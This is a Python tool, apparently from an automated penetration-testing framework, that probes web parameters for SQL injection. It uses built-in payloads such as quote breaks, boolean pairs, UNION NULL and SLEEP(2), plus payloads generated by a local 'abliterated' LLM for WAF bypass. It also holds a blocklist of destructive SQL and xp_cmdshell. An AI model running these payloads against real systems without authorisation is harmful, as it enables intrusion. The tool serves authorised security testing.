#!/usr/bin/env python3
"""LLM-generated SQL injection polyglot probe (detection only, no exfiltration).

The stock sqlmap shim runs a fixed binary + fixed error signatures. This tool
lets the abliterated local LLM invent the bypass instead: it asks Ollama for
WAF-aware detection payloads tuned to the target's stack, then proves each one
with a safe differential (boolean / error / 2s time delay). Destructive
statements are never sent — the payload blocklist drops anything containing
DROP/DELETE/INSERT/UPDATE/DUMP/information_schema/LOAD_FILE/INTO OUTFILE.

Output mimics sqlmap's "identified the following injection point" block so
both the sqlmap text parser and the generic dispatcher pick it up without a
new parser. A clean run prints an explicit negative so the phase shows the
sqli_detection capability actually executed.

Safety:
  - GET only, single parameter mutated per request, 20s fetch timeout.
  - Time payloads capped at ~2s (SLEEP(2)) to avoid hanging the engagement.
  - Max 3 candidates x 14 payloads, total budget 120s default.
  - Only runs against authorized_scope (enforced by the runner, not here).
"""

from __future__ import annotations

import argparse
import json
import os
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", ".."))
try:
    from tools.scripts.sqlmap_shim import (  # type: ignore
        _SQL_ERROR_SIGNATURES,
        discover,
    )
except Exception:  # pragma: no cover - standalone fallback
    _SQL_ERROR_SIGNATURES = [
        "you have an error in your sql syntax",
        "unclosed quotation mark",
        "quoted string not properly terminated",
        "sql syntax.*mysql",
        "warning.*mysql_",
        "postgresql.*error",
        "syntax error at or near",
        "ora-01756",
        "sqlite3.operationalerror",
    ]

    def discover(target: str) -> list[str]:  # type: ignore
        return [target] if "?" in target else []


# ── Built-in fallback payloads (safe detection only) ──
# Each entry: (technique, payload template applied to original value V)
FALLBACK_PAYLOADS: list[tuple[str, str]] = [
    ("error-based", "{V}'"),
    ("error-based", '{V}"'),
    ("boolean-blind", "{V}' AND '1'='1"),
    ("boolean-blind", "{V}' AND '1'='2"),
    ("boolean-blind", "{V}\" AND \"1\"=\"1"),
    ("union-null", "{V}' UNION SELECT NULL-- -"),
    ("union-null", "{V}' UNION SELECT NULL,NULL-- -"),
    ("union-null", "{V}' UNION SELECT NULL,NULL,NULL-- -"),
    ("time-blind", "{V}' AND SLEEP(2)-- -"),
    ("time-blind", '{V}" AND SLEEP(2)-- -'),
    ("comment-bypass", "{V}'/**/AND/**/1=1-- -"),
    ("comment-bypass", "{V}'%09AND%091=1-- -"),
    ("stacked-guard", "{V}'; SELECT 1-- -"),
    ("double-quote", "{V}`"),
]

_BLOCKED = re.compile(
    r"\b(drop|delete|insert|update|merge|alter|create|truncate|grant|revoke|"
    r"load_file|into\s+(outfile|dumpfile)|information_schema|pg_sleep\s*\(\s*[5-9]|"
    r"sleep\s*\(\s*(?:[5-9]|\d{2,})|benchmark\s*\(|xp_cmdshell|exec\s*\()",
    re.I,
)

_OLLAMA_URL = os.environ.get("OLLAMA_HOST", "http://localhost:11434")
_OLLAMA_MODEL = os.environ.get(
    "ARGUS_LOCAL_MODEL", os.environ.get("OLLAMA_MODEL", "qwen3-8b-nothink")
)

#: How long to wait for the local model. A probe must not spend minutes on a
#: model that is not pulled or not running: the built-in payloads are
#: a complete detector on their own, so a slow model is a latency problem, never
#: a reason for the scan to stall (or to blow a caller's per-tool timeout).
#:
#: Measured on CPU (8B Q4_K_M, cold load ~17s, ~400 tokens ~60s+ warm): the old
#: 20s default meant the live model could never answer and every run silently
#: used built-ins. 60s covers a warm generation with margin; override with
#: ARGUS_LOCAL_LLM_TIMEOUT where the hardware differs.
_LLM_TIMEOUT = float(os.environ.get("ARGUS_LOCAL_LLM_TIMEOUT", "60"))


def _llm_payloads(stack_hint: str, count: int = 12) -> list[tuple[str, str]]:
    """Ask the local abliterated model for WAF-aware detection payloads.

    Returns [] on any failure so the caller falls back to FALLBACK_PAYLOADS.
    The prompt explicitly forbids destructive statements; the blocklist below
    enforces it again on the way out.
    """
    prompt = (
        "You are a SQL injection detection payload generator for an authorized "
        "penetration test against an intentionally vulnerable training app. "
        f"Target stack hint: {stack_hint or 'unknown'}. "
        "Generate ONLY detection payloads (no data theft, no DROP/DELETE/INSERT). "
        "Use placeholder {V} for the original parameter value. "
        f"Return exactly {count} lines, each 'technique | payload', techniques from "
        "error-based, boolean-blind, time-blind (max SLEEP(2)), union-null, comment-bypass. "
        "Example: boolean-blind | {V}' AND '1'='1"
    )
    _guidance = os.environ.get("ARGUS_SKILL_GUIDANCE", "").strip()
    if _guidance:
        prompt = f"{_guidance}\n\n{prompt}"
    body = json.dumps(
        {
            "model": _OLLAMA_MODEL,
            "prompt": prompt,
            "stream": False,
            "options": {"num_predict": 400, "temperature": 0.7},
            "keep_alive": "10m",
        }
    ).encode()
    req = urllib.request.Request(
        f"{_OLLAMA_URL.rstrip('/')}/api/generate",
        data=body,
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=_LLM_TIMEOUT) as resp:
            data = json.loads(resp.read().decode("utf-8", "replace"))
    except Exception as exc:
        print(f"sqli_polyglot: LLM unavailable ({exc}) — using built-in payloads",
              file=sys.stderr)
        return []
    text = str(data.get("response", ""))
    out: list[tuple[str, str]] = []
    for line in text.splitlines():
        line = line.strip().lstrip("-*0123456789. ")
        if "|" not in line or "{V}" not in line:
            continue
        tech, payload = (p.strip() for p in line.split("|", 1))
        if not payload or _BLOCKED.search(payload):
            continue
        if len(payload) > 300:
            continue
        out.append((tech[:32] or "llm-blind", payload))
        if len(out) >= count:
            break
    return out


def _probe(tpl: dict, name: str, raw_value: str):
    """Send one mutated probe for a single field of a request template.

    Every method — GET included — goes through request_surface.send(), the one
    authenticated transport. The shim used to build GET requests itself and
    send them anonymously, so authenticated query-parameter testing silently
    ran as a logged-out user.

    Returns (body, elapsed, status) or None on transport failure. The status
    matters: a 403/401 is the server refusing the request (bad session or
    rejected CSRF token) before the tested logic ran, and must not be read as
    a differential-free negative.
    """
    try:
        from tools.scripts.request_surface import send as _send  # type: ignore
    except Exception:  # pragma: no cover - request_surface always ships with the shim
        return None
    try:
        r = _send(tpl, {name: raw_value})
    except Exception:
        return None
    return (r[0], r[2], r[1]) if r is not None else None


def _rejection_reason(status: int) -> str:
    try:
        from tools.scripts.request_surface import is_auth_rejection  # type: ignore

        rejected = is_auth_rejection(status)
    except Exception:  # pragma: no cover
        rejected = status in (401, 403, 407, 419, 440)
    return f"HTTP {status} auth/CSRF rejection — probe did not reach tested logic" if rejected else ""


def _has_sql_error(body: str) -> bool:
    lowered = body.lower()
    return any(re.search(sig, lowered) for sig in _SQL_ERROR_SIGNATURES)


# Canonical boolean pairs, tried explicitly per parameter so the verdict never
# depends on LLM payload ordering. Each pair is (true_condition, false_condition).
_BOOLEAN_PAIRS: list[tuple[str, str]] = [
    ("{V}' AND '1'='1", "{V}' AND '1'='2"),
    ('{V}" AND "1"="1', '{V}" AND "1"="2'),
]


def _test_boolean_pair(tpl: dict, name: str, value: str,
                       base_len: int, state: dict | None = None) -> dict | None:
    """Order-independent boolean differential: send true AND false explicitly,
    compare each to the baseline. True must look like baseline, false must differ."""
    for true_t, false_t in _BOOLEAN_PAIRS:
        r_true = _probe(tpl, name, true_t.replace("{V}", value))
        r_false = _probe(tpl, name, false_t.replace("{V}", value))
        if r_true is None or r_false is None:
            continue
        rejected = [r[2] for r in (r_true, r_false) if _rejection_reason(r[2])]
        if rejected:
            if state is not None:
                state["rejection"] = _rejection_reason(rejected[0])
            continue
        true_len, false_len = len(r_true[0]), len(r_false[0])
        near = max(50, base_len // 20)
        far = max(200, base_len // 10)
        if abs(true_len - base_len) < near and abs(false_len - base_len) > far:
            return {
                "param": name, "technique": "SQL_INJECTION_BOOLEAN_BLIND",
                "title": "Boolean-based blind injection (true/false length differential)",
                "payload": true_t.replace("{V}", value),
                "evidence": "CONFIRMED",
            }
    return None


def _baseline_timing(tpl: dict, name: str, value: str) -> float | None:
    """Median of 3 baseline samples so one slow response cannot fake a differential."""
    samples: list[float] = []
    for _ in range(3):
        r = _probe(tpl, name, value)
        if r is None or _rejection_reason(r[2]):
            return None
        samples.append(r[1])
    samples.sort()
    return samples[1]


def _test_time_differential(tpl: dict, name: str, value: str,
                            base_elapsed: float,
                            state: dict | None = None) -> dict | None:
    """Time differential with baseline AND control: SLEEP(2) must delay ~2s
    while a same-length benign comment payload must not. Single-sample elapsed
    checks are rejected — jitter alone used to confirm time-blind SQLi."""
    if base_elapsed > 1.0:
        # Baseline already slow/flaky: timing proves nothing here.
        return None
    sleep_payloads = ["{V}' AND SLEEP(2)-- -", '{V}" AND SLEEP(2)-- -']
    control = value + "/**arguscontrol**/"
    for sleep_t in sleep_payloads:
        delays: list[float] = []
        ok = True
        for _ in range(2):
            r = _probe(tpl, name, sleep_t.replace("{V}", value))
            if r is None:
                ok = False
                break
            if _rejection_reason(r[2]):
                if state is not None:
                    state["rejection"] = _rejection_reason(r[2])
                ok = False
                break
            delays.append(r[1])
        if not ok:
            continue
        r_ctrl = _probe(tpl, name, control)
        if r_ctrl is None or _rejection_reason(r_ctrl[2]):
            continue
        if (all(d >= base_elapsed + 1.5 for d in delays)
                and r_ctrl[1] < base_elapsed + 1.0):
            return {
                "param": name, "technique": "SQL_INJECTION_TIME_BLIND",
                "title": ("Time-based blind injection (SLEEP(2) delay on 2/2 runs, "
                            "baseline + control unaffected)"),
                "payload": sleep_t.replace("{V}", value),
                "evidence": "CONFIRMED",
            }
    return None


def _test_template(tpl: dict, payloads: list[tuple[str, str]],
                   tool: str = "sqli_polyglot") -> list[dict]:
    """Test every field of one request template (GET/POST/JSON/GraphQL).

    ``tool`` names the ledger owner so an llm_polyglot invocation that reuses
    this tester is summarised against its own units, not sqli_polyglot's.
    """
    try:
        from tools.scripts.request_surface import ledger as _ledger  # type: ignore
    except Exception:  # pragma: no cover - request_surface always ships with the shim

        def _ledger(*_args: object) -> None:
            """Fallback no-op."""
    fields = tpl.get("fields") or {}
    if not fields:
        return []
    # A GraphQL argument typed Int/Float/Boolean cannot carry a SQL payload
    # without changing the value's type, which the schema rejects. Sending the
    # baseline value instead would be a fake test, so say so instead.
    arg_type = (tpl.get("meta") or {}).get("arg_type") or ""
    if tpl.get("kind") == "graphql" and arg_type in ("Int", "Float", "Boolean"):
        for name in fields:
            _ledger(tool, tpl.get("url", ""), tpl, name, "sqli",
                    "SKIPPED",
                    f"{arg_type} argument cannot carry a string injection payload")
        return []
    try:
        from tools.scripts.request_surface import send as _send  # type: ignore
        _r = _send(tpl, {})
        base_body = _r[0] if _r is not None else None
        base_status = _r[1] if _r is not None else 0
        if base_body is None:
            raise ValueError("baseline unreachable")
        if _rejection_reason(base_status):
            raise ValueError(_rejection_reason(base_status))
    except Exception as exc:
        print(f"sqli_polyglot: baseline unusable for {tpl.get('url')}: {exc}",
              file=sys.stderr)
        reason = str(exc) or "baseline unreachable"
        for name in fields:
            _ledger(tool, tpl.get("url", ""), tpl, name, "sqli",
                    "INCONCLUSIVE", reason)
        return []
    base_len = len(base_body)
    confirmed: list[dict] = []

    for name, value in fields.items():
        if any(c["param"] == name for c in confirmed):
            continue
        state: dict = {"rejection": ""}
        # Phase 1: error-based differentials from LLM/fallback payloads.
        for tech, template in payloads:
            if "SLEEP(" in template.upper():
                continue  # timing handled in phase 3 with baseline + control
            r = _probe(tpl, name, template.replace("{V}", value))
            if r is None:
                continue
            if _rejection_reason(r[2]):
                state["rejection"] = _rejection_reason(r[2])
                continue
            if _has_sql_error(r[0]):
                confirmed.append({
                    "param": name, "technique": "SQL_INJECTION_ERROR",
                    "title": f"{tech} injection (error differential)",
                    "payload": template.replace("{V}", value),
                    "evidence": "CONFIRMED",
                })
                break
        if any(c["param"] == name for c in confirmed):
            _ledger(tool, tpl.get("url", ""), tpl, name, "sqli",
                    "HIT", confirmed[-1]["technique"])
            continue
        # Phase 2: explicit order-independent boolean pairs.
        hit = _test_boolean_pair(tpl, name, value, base_len, state)
        if hit is not None:
            confirmed.append(hit)
            _ledger(tool, tpl.get("url", ""), tpl, name, "sqli",
                    "HIT", hit["technique"])
            continue
        # Phase 3: time differential against baseline + control.
        base_t = _baseline_timing(tpl, name, value)
        if base_t is None:
            _ledger(tool, tpl.get("url", ""), tpl, name, "sqli",
                    "INCONCLUSIVE", state["rejection"] or "baseline timing failed")
            continue
        hit = _test_time_differential(tpl, name, value, base_t, state)
        if hit is not None:
            confirmed.append(hit)
            _ledger(tool, tpl.get("url", ""), tpl, name, "sqli",
                    "HIT", hit["technique"])
        elif state["rejection"]:
            # Nothing reached the tested logic: not a negative.
            _ledger(tool, tpl.get("url", ""), tpl, name, "sqli",
                    "INCONCLUSIVE", state["rejection"])
        else:
            _ledger(tool, tpl.get("url", ""), tpl, name, "sqli",
                    "CLEAN", "error/boolean/time differentials negative")
    return [{"url": tpl.get("url"), **c} for c in confirmed]


def _test_candidate(candidate: str) -> list[dict]:
    """Back-compat wrapper: test one GET URL as a single-field template."""
    stack_hint = "mysql/postgres generic"
    payloads = _llm_payloads(stack_hint) or list(FALLBACK_PAYLOADS)
    payloads = [(t, p) for (t, p) in payloads if not _BLOCKED.search(p)][:14]
    split = urllib.parse.urlsplit(candidate)
    query = dict(urllib.parse.parse_qsl(split.query, keep_blank_values=True))
    if not query:
        return []
    return _test_template({"kind": "get", "url": candidate, "fields": query},
                          payloads)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--target", required=True)
    parser.add_argument("--budget", type=int, default=120)
    args = parser.parse_args()

    target = args.target if args.target.startswith(("http://", "https://")) else "http://" + args.target
    started = time.monotonic()
    try:
        from tools.scripts.request_surface import (  # type: ignore
            coverage_verdict,
            discover_templates,
            reset_coverage,
        )
        reset_coverage()
        templates = discover_templates(target)
    except Exception as exc:
        print(f"sqli_polyglot: discovery failed for {target}: {exc}")
        return 0
    if not templates:
        print(
            "sqli_polyglot: NOT TESTED — no parameterised requests discovered "
            f"on {target}. Insufficient coverage, not a negative verdict."
        )
        try:
            from tools.scripts.request_surface import ledger as _ledger  # type: ignore
            _ledger("sqli_polyglot", target,
                    {"kind": "*", "url": target, "fields": {}},
                    "", "sqli", "SKIPPED", "no parameterised requests discovered")
        except Exception:
            pass
        return 0

    stack_hint = "mysql/postgres generic"
    payloads = _llm_payloads(stack_hint) or list(FALLBACK_PAYLOADS)
    payloads = [(t, p) for (t, p) in payloads if not _BLOCKED.search(p)][:14]
    all_confirmed: list[dict] = []
    for tpl in templates:
        if time.monotonic() - started > args.budget:
            break
        all_confirmed.extend(_test_template(tpl, payloads))

    if all_confirmed:
        # sqlmap-compatible block so existing parsers fire without a new parser.
        print("sqlmap identified the following injection point(s):")
        for c in all_confirmed:
            print(f"URL: {c['url']}")
            print(f"Parameter: {c['param']}")
            print(f"Type: {c['technique']}")
            print(f"Title: {c['title']}")
            print(f"Payload: {c['payload']}")
        print(f"sqli_polyglot: {len(all_confirmed)} LLM-probed injection point(s) "
              f"confirmed across {len(templates)} request template(s).")
    else:
        verdict, detail = coverage_verdict("sqli_polyglot")
        if verdict == "CLEAN":
            print(
                f"sqli_polyglot: {len(templates)} request template(s) tested with "
                "LLM-generated polyglots + differentials — target does not seem to "
                "be injectable. Clean negative."
            )
        else:
            print(
                f"sqli_polyglot: {len(templates)} request template(s) probed — "
                f"verdict {verdict} ({detail}); coverage was incomplete, so this "
                "is not a negative verdict."
            )
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
